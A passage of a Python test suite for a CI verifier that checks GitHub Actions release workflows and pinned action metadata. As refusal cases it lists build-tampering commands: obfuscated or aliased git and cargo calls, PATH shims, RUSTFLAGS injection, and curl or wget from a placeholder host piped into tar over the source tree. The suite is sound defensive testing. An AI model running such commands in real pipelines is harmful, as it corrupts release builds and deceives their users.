                self.assertRefused("runs `cargo` after the cargo command", release=release)

    def test_runner_variable_refused(self) -> None:
        self.assertRefused(self._APT_PINNED, apt=self.apt_first('echo "RUSTFLAGS=--cfg d$RUNNER_DEBUG" >> "$GITHUB_ENV"'))
        self.assertRefusedBeforeCargo('echo "RUSTFLAGS=--cfg d$RUNNER_DEBUG" >> "$GITHUB_ENV"')

    _TAG_REF = "          ref: ${{ needs.resolve-tag.outputs.tag }}\n"

    def test_release_checkout_ref_is_the_tag_only(self) -> None:
        for ref in ("main", "${{ github.event.inputs.ref }}", "${{ needs.resolve-tag.outputs.tag }}x"):
            with self.subTest(ref=ref):
                release = self.swap(_RT_RELEASE, self._TAG_REF, f"          ref: {ref}\n")
                self.assertRefused("release.yml job 'build' step 1.with.ref is", release=release)
                self.assertRefused("release.yml job 'build-freebsd' step 1.with.ref is", release=release)
        release = self.swap(_RT_RELEASE, self._TAG_REF, self._TAG_REF + "          fetch-depth: 0\n")
        self.assertRefused("release.yml job 'build' step 1.with has keys", release=release)
        release = self.swap(_RT_RELEASE, "    needs: resolve-tag\n", "")
        self.assertRefused("release.yml job 'build' must need `resolve-tag`", release=release)
        second = "      - uses: actions/checkout@0000000000000000000000000000000000000000\n        with:\n          ref: main\n"
        ci, release = self.before_cargo(second)
        self.assertRefused("release.yml job 'build' step 3 runs `actions/checkout@", ci, release)
        self.assertRefused("release.yml job 'build' step 3 has keys", ci, release)

    def test_quoted_and_unquoted_cargo_arguments_differ(self) -> None:
        self.assertRefused("ci.yml job 'release-targets-run' step 3.run is", self.swap(_RT_CI, '--target "$TARGET"', "--target $TARGET"))

    def test_second_cargo_invocation_refused(self) -> None:
        upload = "      - uses: actions/upload-artifact@0000000000000000000000000000000000000000\n"
        for line in (
            "RUSTFLAGS=--cfg=evil cargo build --release -p ipe",
            "command cargo build --release -p ipe",
            "exec cargo build --release -p ipe",
            "env RUSTFLAGS=x cargo build --release -p ipe",
            "time cargo build --release -p ipe",
            "echo -p | xargs cargo build",
            "sh -c 'cargo build --release -p ipe'",
            "c=cargo; $c build",
            'c""argo build',
            "/usr/bin/CARGO.exe build",
        ):
            with self.subTest(line=line):
                release = self.swap(_RT_RELEASE, "            cp target/release/ipe dist/ipe\n", f"            cp target/release/ipe dist/ipe\n            {line}\n")
                self.assertRefused("release.yml job 'build-freebsd' step 2 with.run (after the cargo line) runs `cargo`", release=release)
                later = f"      - shell: bash\n        run: {line}\n"
                release = self.swap(_RT_RELEASE, upload, later + upload)
                self.assertRefused("release.yml job 'build-freebsd' step 3 run: runs `cargo`", release=release)
                native = self.swap(_RT_RELEASE, '          mkdir -p dist\n          cp "', f"          mkdir -p dist\n          {line}\n          cp \"")
                self.assertRefused("release.yml job 'build' step 4 run: runs `cargo`", release=native)
        # A cargo step only ci.yml runs is a step its pins do not hold.
        self.assertRefused("ci.yml job 'release-targets-run' has 4 steps", _RT_CI + "      - shell: bash\n        run: cargo build\n")

    _CHECKOUT = "      - uses: actions/checkout@0000000000000000000000000000000000000000\n"
    _UPLOAD = "      - uses: actions/upload-artifact@0000000000000000000000000000000000000000\n"

    def test_first_step_is_the_only_checkout(self) -> None:
        # With no `ref`, on a dispatch, a second checkout builds the dispatching branch over the tag.
        for second in (self._CHECKOUT, self._CHECKOUT + "        with:\n          fetch-depth: 0\n"):
            with self.subTest(second=second):
                ci, release = self.before_cargo(second)
                self.assertRefused("release.yml job 'build' step 3 runs `actions/checkout@", ci, release)
                self.assertRefused("ci.yml job 'release-targets-run' step 3 runs `actions/checkout@", ci, release)
        # After the cargo step too, and in the FreeBSD jobs.
        release = self.swap(_RT_RELEASE, self._UPLOAD, self._CHECKOUT + self._UPLOAD)
        self.assertRefused("release.yml job 'build-freebsd' step 3 runs `actions/checkout@", release=release)
        release = self.swap(_RT_RELEASE, "      - name: Stage\n", self._CHECKOUT + "      - name: Stage\n")
        self.assertRefused("release.yml job 'build' step 4 runs `actions/checkout@", release=release)
        self.assertRefused("release-targets.yml job 'release-targets-freebsd' step 3 runs `actions/checkout@", manual=_RT_MANUAL + self._CHECKOUT)
        # And in a local action a job step uses, at any depth.
        checkout = "    - uses: actions/checkout@0000000000000000000000000000000000000000\n"
        self.assertRefused(
            "release.yml job 'build' step 2 -> ./.github/actions/release-target-toolchain step 3 runs `actions/checkout@",
            toolchain=_RT_TOOLCHAIN + checkout,
        )
        self.assertRefused(
            "release.yml job 'build' step 2 -> ./.github/actions/release-target-toolchain step 1 -> "
            "./.github/actions/rust-toolchain-pinned step 5 runs `actions/checkout@",
            action=_RT_ACTION + checkout,
        )
        ci = self.swap(_RT_CI, "      - uses: actions/checkout@0000000000000000000000000000000000000000\n      - uses: ./", "      - uses: ./")
        self.assertRefused("ci.yml job 'release-targets-run' step 1 has keys", ci)

    def test_checkout_is_recognised_case_insensitively(self) -> None:
        # GitHub reads owner and repo case-insensitively.
        for spelling in ("Actions/Checkout", "ACTIONS/checkout", "actions/checkout/sub"):
            with self.subTest(spelling=spelling):
                second = f"      - uses: {spelling}@0000000000000000000000000000000000000000\n        with:\n          ref: main\n"
                release = self.swap(_RT_RELEASE, "      - name: Stage\n", second + "      - name: Stage\n")
                self.assertRefused(f"release.yml job 'build' step 4 runs `{spelling}@", release=release)
                ci, release = self.before_cargo(second)
                self.assertRefused(f"release.yml job 'build' step 3 runs `{spelling}@", ci, release)
                first = self.swap(_RT_CI, "actions/checkout@0000000000000000000000000000000000000000\n      - uses: ./", f"{spelling}@0000000000000000000000000000000000000000\n      - uses: ./")
                self.assertRefused("ci.yml job 'release-targets-run' step 1.uses is", first)
        # The shared step's path is matched exactly, case included.
        for path in ("./.github/actions/Release-Target-Toolchain", "./.github/actions/release-target-toolchain/", ".github/actions/release-target-toolchain"):
            with self.subTest(path=path):
                ci = self.swap(_RT_CI, "      - uses: ./.github/actions/release-target-toolchain\n", f"      - uses: {path}\n")
                self.assertRefused("ci.yml job 'release-targets-run' step 2.uses is", ci)
        upper = self.swap(_RT_RELEASE, self._UPLOAD, self._UPLOAD.replace("actions/upload-artifact", "Actions/Upload-Artifact"))
        upper = self.swap(upper, "name: ipe-freebsd-x64\n", "name: ipe-unexpected\n")
        self.assertRefused("publishes 'ipe-unexpected' but its completeness gate does not expect it", release=upper)

    def test_tree_mover_before_cargo_refused(self) -> None:
        for line in (
            "git fetch origin main && git checkout FETCH_HEAD",
            "GIT_DIR=.git git checkout main",
            "command git checkout main",
            "sudo git reset --hard origin/main",
            'g""it checkout main',
            "sh -c 'g\"\"it checkout main'",
            "/usr/bin/GIT.exe checkout main",
            "gh pr checkout 1",
            "gi\\\nt checkout main",
        ):
            with self.subTest(line=line):
                self.assertRefusedBeforeCargo(line)
        action = self.swap(_RT_ACTION, "        set -euo pipefail\n", "        set -euo pipefail\n        git checkout main\n")
        self.assertRefused("rust-toolchain-pinned' step 1.run is", action=action)
        # A step naming neither `git` nor `gh` is refused too: before the cargo
        # command only the pinned steps run.
        self.assertRefusedBeforeCargo("ls .github")
        ci, release = self.before_cargo("      - shell: bash\n        env:\n          GH_TOKEN: x\n        run: ls .github\n")
        self.assertRefused("release.yml job 'build' step 3.env has keys", ci, release)
        action = self.swap(_RT_ACTION, "      run: rustc --version\n", "      run: rustc --version\n\n    - shell: bash\n      run: rustc --version\n")
        self.assertRefused("rust-toolchain-pinned' has 5 steps where its pin has 4", action=action)

    def test_program_named_at_run_time_before_cargo_refused(self) -> None:
        for line in ("\"$(printf '\\x67it')\" checkout main", "$TOOL checkout main", "env $TOOL checkout main", 'eval "$TOOL"'):
            with self.subTest(line=line):
                self.assertRefusedBeforeCargo(line)

    def test_glob_built_program_name_before_cargo_refused(self) -> None:
        for line in (
            "[g]it checkout main",
            "/usr/bin/[g]it checkout main",
            "/usr/*/gi? checkout main",
            "[c]argo build --release -p ipe",
            "RUSTFLAGS=--cfg=evil [c]argo build --release -p ipe",
        ):
            with self.subTest(line=line):
                self.assertRefusedBeforeCargo(line)

    def test_alias_or_hashed_program_before_cargo_refused(self) -> None:
        for line in (
            "shopt -s expand_aliases; alias x=/usr/bin/[g]it",
            "hash -p /usr/bin/[g]it x; x checkout main",
            "hash -p /tmp/shim/fake x; x build",
            "x() { /usr/bin/[g]it \"$@\"; }; x checkout main",
            "PATH=/tmp/shim:$PATH",
        ):
            with self.subTest(line=line):
                self.assertRefusedBeforeCargo(line)

    def test_tree_moved_without_naming_git_before_cargo_refused(self) -> None:
        for line in (
            "curl -sSL https://example.invalid/t.tgz | tar xz --strip-components=1",
            "wget -qO- https://example.invalid/t.tgz | tar xz",
            "rsync -a /tmp/tree/ ./",
            "python3 -c \"import shutil; shutil.copytree('/tmp/tree', '.', dirs_exist_ok=True)\"",
            "cp -r /tmp/tree/. .",
        ):
            with self.subTest(line=line):
                self.assertRefusedBeforeCargo(line)

    def test_compiler_at_or_after_cargo_refused(self) -> None:
        later = "      - shell: bash\n        run: rustc -O src/main.rs -o dist/ipe\n"
        release = self.swap(_RT_RELEASE, "  build-freebsd:\n", later + "  build-freebsd:\n")
        self.assertRefused("release.yml job 'build' step 5 run: runs `rustc` after the cargo command", release=release)
        release = self.swap(_RT_RELEASE, "            cp target/release/ipe dist/ipe\n", "            rustc -O src/main.rs -o dist/ipe\n")
        self.assertRefused("release.yml job 'build-freebsd' step 2 with.run (after the cargo line) runs `rustc`", release=release)
        # A cargo subcommand binary is a cargo invocation too.
        zig = "      - shell: bash\n        run: cargo-zigbuild zigbuild --release -p ipe\n"
        release = self.swap(_RT_RELEASE, "  build-freebsd:\n", zig + "  build-freebsd:\n")
        self.assertRefused("release.yml job 'build' step 5 run: runs `cargo` after the cargo command", release=release)
        # Before the cargo step rustc only reports its version, in the one pinned step.
        action = _RT_ACTION + "    - shell: bash\n      run: rustc -O src/main.rs\n"
        self.assertRefused("rust-toolchain-pinned' has 5 steps where its pin has 4", action=action)
        action = self.swap(_RT_ACTION, "      run: rustc --version\n", "      run: rustc -O src/main.rs\n")
        self.assertRefused("rust-toolchain-pinned' step 3.run is", action=action)

    def test_run_steps_name_bash(self) -> None:
        for shell in ("cmd", "pwsh", "sh", "bash -c 'git checkout main; bash {0}'"):
            with self.subTest(shell=shell):
                apt = self.swap(_RT_APT, "      shell: bash\n      env:", f"      shell: {shell}\n      env:")
                self.assertRefused(
                    "release.yml job 'build' step 2 -> ./.github/actions/release-target-toolchain step 2 -> "
                    f"./.github/actions/apt-install step 1 runs under `shell: {shell!r}`",
                    apt=apt,
                )
                release = self.swap(_RT_RELEASE, "        shell: bash\n        env:\n          TARGET: ${{ matrix.target }}\n          EXT:", f"        shell: {shell}\n        env:\n          TARGET: ${{{{ matrix.target }}}}\n          EXT:")
                self.assertRefused(f"release.yml job 'build' step 4 runs under `shell: {shell!r}`", release=release)
        # The runner's default shell is PowerShell on Windows.
        apt = self.swap(_RT_APT, "      shell: bash\n      env:", "      env:")
        self.assertRefused("apt-install step 1 runs under `shell: None`", apt=apt)
        later = "      - run: echo after\n"
        release = self.swap(_RT_RELEASE, "  build-freebsd:\n", later + "  build-freebsd:\n")
        self.assertRefused("release.yml job 'build' step 5 runs under `shell: None`", release=release)
        action = self.swap(_RT_ACTION, "      shell: bash\n      run: |\n", "      shell: pwsh\n      run: |\n")
        self.assertRefused("rust-toolchain-pinned step 1 runs under `shell: 'pwsh'`", action=action)


action_metadata = sys.modules["action_metadata"]
_AM = action_metadata
_VM_DECL = """\
name: vm
inputs:
  sync-time:
    description: sync
  run:
    description: run
  token:
    required: true
    default: ${{ github.token }}
  usesh:
    deprecationMessage: ignored
runs:
  using: node20
  main: index.js
"""


def _tree(*entries: tuple[bytes, str, str]) -> bytes:
    """A git tree object body from (mode, name, object id) entries."""
    return b"".join(mode + b" " + name.encode("utf-8") + b"\0" + bytes.fromhex(oid) for mode, name, oid in entries)


class _PinObjects:
    """The git objects of one synthetic pinned commit: its root tree, the
    trees down `subpath`, and the action metadata blob."""

    def __init__(
        self, yml: str | bytes = _VM_DECL, subpath: tuple[str, ...] = (), fname: str = "action.yml",
        leaf_extra: tuple[tuple[bytes, str, str], ...] = (), mode: bytes = b"100644",
        commit_head: bytes | None = None,
    ) -> None:
        self.objects: dict[str, object] = {}
        blob = self.put("blob", yml if isinstance(yml, bytes) else yml.encode("utf-8"))
        tid = self.put("tree", _tree((mode, fname, blob), *leaf_extra))
        for seg in reversed(subpath):
            tid = self.put("tree", _tree((b"40000", seg, tid)))
        head = commit_head if commit_head is not None else b"tree " + tid.encode("ascii") + b"\n"
        self.sha = self.put("commit", head + b"author a <a@a> 0 +0000\n\nmsg\n")

    def put(self, otype: str, data: bytes) -> str:
        oid = _AM.object_id(otype, data)
        self.objects[oid] = _AM.GitObject(otype, data)
        return oid

    def text(self) -> str:
        return _AM.serialise(self.objects)  # type: ignore[arg-type]


class TestActionInputs(unittest.TestCase):
    """Check 24: every `with:` key is an input its pinned action declares,
    proven from the content-addressed objects of the pinned commit; every
    record is refused unless it re-hashes and re-walks to exactly that pin."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.fx = WorkflowFixture(os.path.join(self._tmp.name, "repo"))
        self.records = os.path.join(self._tmp.name, "ci", "action-metadata")
        # The fixture actions (`vendor/vm`, at the root and the two subpaths
        # the walk tests use) are classified as saving no cache.
        free = {("vendor/vm", ""), ("vendor/vm", "sub/dir"), ("vendor/vm", "sub/gone")}
        patch = mock.patch.object(cache_keys, "CACHE_FREE", cache_keys.CACHE_FREE | free)
        patch.start()
        self.addCleanup(patch.stop)

    def record(self, pin: _PinObjects, owner: str = "vendor", repo: str = "vm", text: str | None = None) -> str:
        path = os.path.join(self.records, owner, repo, f"{pin.sha}.json")
        _write(path, pin.text() if text is None else text)
        return path

    def step(self, uses: str, with_: str = "") -> None:
        body = f"        with:\n{textwrap.indent(with_, '          ')}" if with_ else ""
        self.fx.workflow(
            "ci.yml",
            f"on: push\njobs:\n  j:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: {uses}\n{body}",
        )

    def errors(self, script_actions: dict | None = None) -> list[str]:
        scratch: list[str] = []
        wfs = _load(self.fx.root, scratch)
        actions = check_workflow_steps(wfs, scratch)
        errors: list[str] = []
        verify_manifest.check_action_inputs(
            wfs, actions, errors, records_dir=self.records, script_actions={} if script_actions is None else script_actions
        )
        return errors

    def assertRefused(self, kind: str, *needles: str, script_actions: dict | None = None) -> None:
        errors = self.errors(script_actions)
        hits = [e for e in errors if e.endswith(f"[{kind}]") and all(n in e for n in needles)]
        self.assertTrue(hits, (kind, needles, errors))

    def proven_step(self, with_: str, pin: _PinObjects | None = None, path: str = "") -> _PinObjects:
        pin = pin or _PinObjects()
        self.record(pin)
        self.step(f"vendor/vm{path}@{pin.sha}", with_)
        return pin

    # ---- step `with:` keys against the proven inputs ----

    def test_declared_keys_pass(self) -> None:
        self.proven_step("sync-time: false\nrun: echo\n")
        self.assertEqual(self.errors(), [])

    def test_undeclared_key_refused_naming_the_declared_inputs(self) -> None:
        self.proven_step("synctime: false\n")
        self.assertRefused("ACTION_INPUT_UNDECLARED", "with.synctime", "declared: ['run', 'sync-time', 'token', 'usesh']")

    def test_case_variant_refused_naming_the_declared_spelling(self) -> None:
        self.proven_step("Sync-Time: false\n")
        self.assertRefused("ACTION_INPUT_CASE_VARIANT", "with.Sync-Time", "'sync-time'")

    def test_fold_equal_key_pair_refused(self) -> None:
        self.proven_step("sync-time: false\nSYNC-TIME: false\n")
        self.assertRefused("ACTION_INPUT_CASE_VARIANT", "fold equal")

    def test_required_input_without_default_must_be_passed(self) -> None:
        yml = _VM_DECL.replace("    default: ${{ github.token }}\n", "")
        self.proven_step("run: echo\n", _PinObjects(yml))
        self.assertRefused("ACTION_INPUT_REQUIRED_MISSING", "'token'")
        self.proven_step("run: echo\ntoken: x\n", _PinObjects(yml))
        self.assertEqual(self.errors(), [])

    def test_required_input_with_default_may_be_left_out(self) -> None:
        self.proven_step("run: echo\n")
        self.assertEqual(self.errors(), [])

    def test_deprecated_input_refused(self) -> None:
        self.proven_step("usesh: true\n")
        self.assertRefused("ACTION_INPUT_DEPRECATED", "with.usesh")

    def test_non_string_key_refused(self) -> None:
        self.proven_step("1: x\n")
        self.assertRefused("ACTION_INPUT_UNDECLARED", "is not a string")

    def test_with_on_a_run_step_refused(self) -> None:
        self.fx.workflow(
            "ci.yml", "on: push\njobs:\n  j:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo\n        with:\n          a: b\n"
        )
        self.assertRefused("ACTION_INPUT_UNDECLARED", "runs no action")

    # ---- cache writers: every cache-declaring action is modelled ----

    def test_unmodelled_cache_input_refused(self) -> None:
        for name in ("cache-dir", "Save-Cache", "nocache"):
            with self.subTest(name=name):
                yml = _VM_DECL.replace("inputs:\n", f"inputs:\n  {name}:\n    description: c\n")
                self.proven_step("run: echo\n", _PinObjects(yml))
                self.assertRefused("CACHE_WRITER_UNMODELLED", "'vendor/vm@", f"[{name!r}]")

    def test_modelled_cache_action_passes(self) -> None:
        yml = _VM_DECL.replace("inputs:\n", "inputs:\n  cache-dir:\n    description: c\n")
        row = cache_keys.CacheWriter("vendor/vm", (("cache-dir", None),), key_model=cache_keys.KeyModel.FORCED_OFF)
        with mock.patch.dict(cache_keys.CACHE_WRITERS, {("vendor/vm", "*"): row}):
            self.proven_step("run: echo\n", _PinObjects(yml))
            self.assertEqual(self.errors(), [])

    def test_unclassified_action_refused(self) -> None:
        with mock.patch.object(cache_keys, "CACHE_FREE", frozenset()):
            self.proven_step("run: echo\n")
            self.assertRefused("CACHE_WRITER_UNMODELLED", "'vendor/vm@", "`CACHE_FREE`")
        # A row classifies one subpath, not its siblings.
        self.proven_step("run: echo\n", _PinObjects(subpath=("sub", "other")), "/sub/other")
        self.assertRefused("CACHE_WRITER_UNMODELLED", "'vendor/vm/sub/other@", "`CACHE_FREE`")

    def test_cache_free_action_declaring_a_cache_input_refused(self) -> None:
        yml = _VM_DECL.replace("inputs:\n", "inputs:\n  cache-dir:\n    description: c\n")
        self.proven_step("run: echo\n", _PinObjects(yml))
        self.assertRefused("CACHE_WRITER_UNMODELLED", "'vendor/vm@", "['cache-dir']")

    def test_cache_writer_row_naming_an_undeclared_input_refused(self) -> None:
        row = cache_keys.CacheWriter("vendor/vm", (("save-if", None),), key_model=cache_keys.KeyModel.FORCED_OFF)
        with mock.patch.dict(cache_keys.CACHE_WRITERS, {("vendor/vm", "*"): row}):
            self.proven_step("run: echo\n")
            self.assertRefused("CACHE_WRITER_ROW_INVALID", "CACHE_WRITERS", "['save-if']")

    def test_live_cache_writers_modelled(self) -> None:
        errors: list[str] = []
        wfs = _load(os.path.dirname(HERE), errors)
        actions = check_workflow_steps(wfs, errors)
        verify_manifest.check_action_inputs(wfs, actions, errors)
        self.assertFalse([e for e in errors if "CACHE_WRITER" in e], errors)

    # ---- records: presence, staleness, names ----

    def test_missing_record_refused_naming_the_write_command(self) -> None:
        self.step(f"vendor/vm@{_PinObjects().sha}", "run: echo\n")
        self.assertRefused("ACTION_METADATA_MISSING", "vendor/vm/", "python3 .github/ci/action_metadata.py --write")

    def test_record_lookup_folds_owner_and_repo(self) -> None:
        pin = _PinObjects()
        self.record(pin)
        self.step(f"Vendor/VM@{pin.sha}", "run: echo\n")
        self.assertEqual(self.errors(), [])

    def test_stale_record_refused(self) -> None:
        self.proven_step("run: echo\n")
        self.record(_PinObjects(_VM_DECL + "# other\n"))
        self.assertRefused("ACTION_METADATA_STALE", "no step uses this pin")

    def test_misnamed_record_paths_refused(self) -> None:
        pin = self.proven_step("run: echo\n")
        for rel in (f"Vendor/vm/{pin.sha}.json", f"vendor/VM/{pin.sha}.json", "vendor/vm/short.json",
                    f"vendor/vm/{pin.sha.upper()}.json", "vendor/stray.json", "stray.txt"):
            with self.subTest(rel=rel):
                bad = os.path.join(self.records, rel)
                _write(bad, pin.text())
                self.assertRefused("ACTION_METADATA_MALFORMED", "is not")
                os.remove(bad)
                for d in (os.path.dirname(bad), os.path.dirname(os.path.dirname(bad))):
                    if d.startswith(self.records + os.sep) and not os.listdir(d):
                        os.rmdir(d)
        link = os.path.join(self.records, "vendor", "vm", "f" * 40 + ".json")
        os.symlink(os.path.join(self.records, "vendor", "vm", f"{pin.sha}.json"), link)
        self.assertRefused("ACTION_METADATA_MALFORMED", "record file")

    # ---- records: strict decode ----

    def test_record_outside_its_schema_refused(self) -> None:
        pin = _PinObjects()
        good = pin.text()
        oid = next(iter(pin.objects))
        for text, needle in (
            ('{"objects": {}, "objects": {}}', "duplicate key"),
            ('{"objects": {}, "extra": 1}', "exactly {'objects'}"),
            (good.replace('"base64"', '"b64"', 1), "exactly `type` and `base64`"),
            (good.replace('"blob"', '"tag"', 1), "want commit, tree or blob"),
            (json.dumps({"objects": {oid: {"type": "blob", "base64": "!!!"}}}), "strict base64"),
            (json.dumps({"objects": {oid.upper(): {"type": "blob", "base64": ""}}}), "40 lowercase hex"),
            (json.dumps({"objects": {f"{i:040x}": {"type": "blob", "base64": ""} for i in range(_AM.OBJECTS_CEILING + 1)}}),
             "ceiling"),
            (json.dumps({"objects": {oid: {"type": "blob", "base64": "A" * (_AM.OBJECT_CEILING * 2)}}}), "ceiling"),
            ("[]", "exactly {'objects'}"),
            ("{", "strict JSON"),
        ):
            with self.subTest(needle=needle, text=text[:60]):
                self.record(pin, text=text)
                self.step(f"vendor/vm@{pin.sha}", "run: echo\n")
                self.assertRefused("ACTION_METADATA_MALFORMED", needle)

    def test_record_nested_past_the_recursion_limit_refused(self) -> None:
        pin = _PinObjects()
        depth = 100_000
        self.record(pin, text='{"objects": ' + "[" * depth + "]" * depth + "}")
        self.step(f"vendor/vm@{pin.sha}", "run: echo\n")
        self.assertRefused("ACTION_METADATA_MALFORMED", "strict JSON")

    def test_record_not_in_its_canonical_text_refused(self) -> None:
        pin = _PinObjects()
        good = pin.text()
        b64 = _AM.base64.b64encode(b"A").decode("ascii")
        pin.put("blob", b"A")
        padded = pin.text().replace(f'"{b64}"', '"QR=="', 1)
        self.assertNotEqual(b64, "QR==")
        for text in (json.dumps(json.loads(good)), good.rstrip("\n"), good.replace("  ", "   "), padded):
            with self.subTest(text=text[:40]):
                self.record(pin, text=text)
                self.step(f"vendor/vm@{pin.sha}", "run: echo\n")
                self.assertRefused("ACTION_METADATA_MALFORMED", "canonical text")

    def test_record_over_the_file_ceiling_refused(self) -> None:
        pin = _PinObjects()
        self.record(pin, text=" " * (_AM.RECORD_CEILING + 1))
        self.step(f"vendor/vm@{pin.sha}", "run: echo\n")
        self.assertRefused("ACTION_METADATA_MALFORMED", f"exceeds {_AM.RECORD_CEILING} bytes")

    def test_serialised_record_round_trips_through_the_proof(self) -> None:
        pin = _PinObjects(subpath=("a", "b"))
        record = _AM.ActionRecord.parse(pin.text().encode("utf-8"))
        self.assertIsInstance(record, _AM.ActionRecord)
        assert isinstance(record, _AM.ActionRecord)
        self.assertEqual(record.objects, pin.objects)
        proven = _AM.prove(pin.sha, [("a", "b")], record)
        self.assertIsInstance(proven, dict)
        assert isinstance(proven, dict)
        self.assertEqual(proven[("a", "b")].declared, frozenset({"sync-time", "run", "token", "usesh"}))

    # ---- records: content-addressed proof ----

    def test_flipped_byte_in_any_object_refused(self) -> None:
        for otype in ("blob", "tree", "commit"):
            with self.subTest(otype=otype):
                pin = _PinObjects()
                oid = next(o for o, obj in pin.objects.items() if obj.type == otype)  # type: ignore[attr-defined]
                obj = pin.objects[oid]
                flipped = bytes([obj.data[0] ^ 1]) + obj.data[1:]  # type: ignore[attr-defined]
                pin.objects[oid] = _AM.GitObject(otype, flipped)
                self.proven_step("run: echo\n", pin)
                self.assertRefused("ACTION_METADATA_UNPROVEN", "does not hash to its id")
                os.remove(os.path.join(self.records, "vendor", "vm", f"{pin.sha}.json"))

    def test_object_stored_under_another_type_refused(self) -> None:
        pin = _PinObjects()
        blob = next(o for o, obj in pin.objects.items() if obj.type == "blob")  # type: ignore[attr-defined]
        data = pin.objects.pop(blob).data  # type: ignore[attr-defined]
        pin.put("tree", data)
        self.proven_step("run: echo\n", pin)
        self.assertRefused("ACTION_METADATA_UNPROVEN", "does not hold")

    def test_extra_object_refused(self) -> None:
        pin = _PinObjects()
        pin.put("blob", b"unreached")
        self.proven_step("run: echo\n", pin)
        self.assertRefused("ACTION_METADATA_UNPROVEN", "no walk reads")

    def test_missing_object_refused(self) -> None:
        pin = _PinObjects()
        blob = next(o for o, obj in pin.objects.items() if obj.type == "blob")  # type: ignore[attr-defined]
        del pin.objects[blob]
        self.proven_step("run: echo\n", pin)
        self.assertRefused("ACTION_METADATA_UNPROVEN", f"needs blob {blob}")

    def test_commit_without_a_tree_first_line_refused(self) -> None:
        for head in (b"parent " + b"0" * 40 + b"\n", b"tree " + b"Z" * 40 + b"\n", b"tree 00\n"):
            with self.subTest(head=head):
                self.proven_step("run: echo\n", _PinObjects(commit_head=head))
                self.assertRefused("ACTION_METADATA_UNPROVEN", "`tree <40-hex>`")

    def test_malformed_tree_refused(self) -> None:
        for data, needle in (
            (b"100644 action.yml\0" + b"\x01" * 5, "truncated in its object id"),
            (b"100644", "before its mode ends"),
            (b"100644 action.yml", "before its name ends"),
            (b"10x644 action.yml\0" + b"\x01" * 20, "not octal"),
            (b"100644 \0" + b"\x01" * 20, "empty name"),
            (b"100644 a\0" + b"\x01" * 20 + b"100644 a\0" + b"\x01" * 20, "twice"),
        ):
            with self.subTest(needle=needle):
                pin = _PinObjects()
                pin.objects = {}
                tid = pin.put("tree", data)
                pin.sha = pin.put("commit", b"tree " + tid.encode("ascii") + b"\n\nmsg\n")
                self.proven_step("run: echo\n", pin)
                self.assertRefused("ACTION_METADATA_UNPROVEN", needle)

    def test_action_file_must_be_exactly_one_regular_file(self) -> None:
        other = _AM.object_id("blob", _VM_DECL.encode("utf-8"))
        for pin, needle in (
            (_PinObjects(leaf_extra=((b"100644", "action.yaml", other),)), "both action.yml and action.yaml"),
            (_PinObjects(fname="README.md"), "neither action.yml nor action.yaml"),
            (_PinObjects(mode=b"120000"), "not a regular file"),
            (_PinObjects(mode=b"40000"), "not a regular file"),
        ):
            with self.subTest(needle=needle):
                if needle.startswith("neither"):
                    blob = next(o for o, obj in pin.objects.items() if obj.type == "blob")  # type: ignore[attr-defined]
                    del pin.objects[blob]
                self.proven_step("run: echo\n", pin)
                self.assertRefused("ACTION_METADATA_UNPROVEN", needle)
                os.remove(os.path.join(self.records, "vendor", "vm", f"{pin.sha}.json"))

    def test_action_yaml_spelling_is_read(self) -> None:
        self.proven_step("run: echo\n", _PinObjects(fname="action.yaml"))
        self.assertEqual(self.errors(), [])

    def test_action_metadata_outside_strict_yaml_refused(self) -> None:
        for yml, needle in (
            (_VM_DECL.replace("  run:\n    description: run\n", "  run: &a\n    description: run\n  other: *a\n"), "strict YAML"),
            (_VM_DECL + "inputs: {}\n", "strict YAML"),
            (b"inputs: \xff\n", "is not UTF-8"),
        ):
            with self.subTest(needle=needle):
                self.proven_step("run: echo\n", _PinObjects(yml))
                self.assertRefused("ACTION_METADATA_UNPROVEN", needle)
                for f in os.listdir(os.path.join(self.records, "vendor", "vm")):
                    os.remove(os.path.join(self.records, "vendor", "vm", f))

    def test_action_metadata_outside_its_shape_refused(self) -> None:
        for yml, needle in (
            (_VM_DECL.replace("  run:\n    description: run\n", "  Sync-Time:\n    description: twin\n"), "fold equal"),
            (_VM_DECL.replace("  using: node20\n", ""), "`runs.using` string"),
            ("inputs: []\nruns:\n  using: node20\n", "`inputs` is not a mapping"),
            ("inputs:\n  a: 1\nruns:\n  using: node20\n", "not a mapping or null"),
            ("inputs:\n  a:\n    required: 'true'\nruns:\n  using: node20\n", "not a bool"),
            ("- a\n", "is not a mapping"),
            ("inputs:\n  input: {}\n  \u0131nput: {}\nruns:\n  using: node20\n", "fold equal"),
            ("inputs:\n  a b: {}\n  a_b: {}\nruns:\n  using: node20\n", "fold equal"),
        ):
            with self.subTest(needle=needle):
                self.proven_step("run: echo\n", _PinObjects(yml))
                self.assertRefused("ACTION_METADATA_UNPROVEN", needle)
                for f in os.listdir(os.path.join(self.records, "vendor", "vm")):
                    os.remove(os.path.join(self.records, "vendor", "vm", f))

    def test_subpath_walks_to_its_own_metadata(self) -> None:
        pin = _PinObjects(subpath=("sub", "dir"))
        self.proven_step("run: echo\n", pin, "/sub/dir")
        self.assertEqual(self.errors(), [])
        self.step(f"vendor/vm/sub/gone@{pin.sha}", "run: echo\n")
        self.assertRefused("ACTION_METADATA_UNPROVEN", "segment 'gone' is not a directory at the pin")

    def test_subpath_segment_must_be_a_tree_entry(self) -> None:
        for mode in (b"120000", b"160000", b"100644"):
            with self.subTest(mode=mode):
                pin = _PinObjects()
                leaf = next(o for o, obj in pin.objects.items() if obj.type == "tree")  # type: ignore[attr-defined]
                del pin.objects[pin.sha]
                root = pin.put("tree", _tree((mode, "sub", leaf)))
                pin.sha = pin.put("commit", b"tree " + root.encode("ascii") + b"\n\nmsg\n")
                self.proven_step("run: echo\n", pin, "/sub")
                self.assertRefused("ACTION_METADATA_UNPROVEN", "segment 'sub' is not a directory at the pin")
                os.remove(os.path.join(self.records, "vendor", "vm", f"{pin.sha}.json"))

    def test_dot_segment_in_a_pin_refused(self) -> None:
        self.assertIsInstance(_AM.RemotePin.parse("vendor/vm/..@" + "0" * 40), _AM.Refusal)
        self.assertIsInstance(_AM.RemotePin.parse("vendor/vm/a//b@" + "0" * 40), _AM.Refusal)
        self.assertIsInstance(_AM.RemotePin.parse("vendor/vm@v1"), _AM.Refusal)
        pin = _AM.RemotePin.parse("Vendor/VM/a/b@" + "0" * 40)
        self.assertEqual(pin, _AM.RemotePin("Vendor", "VM", ("a", "b"), "0" * 40))
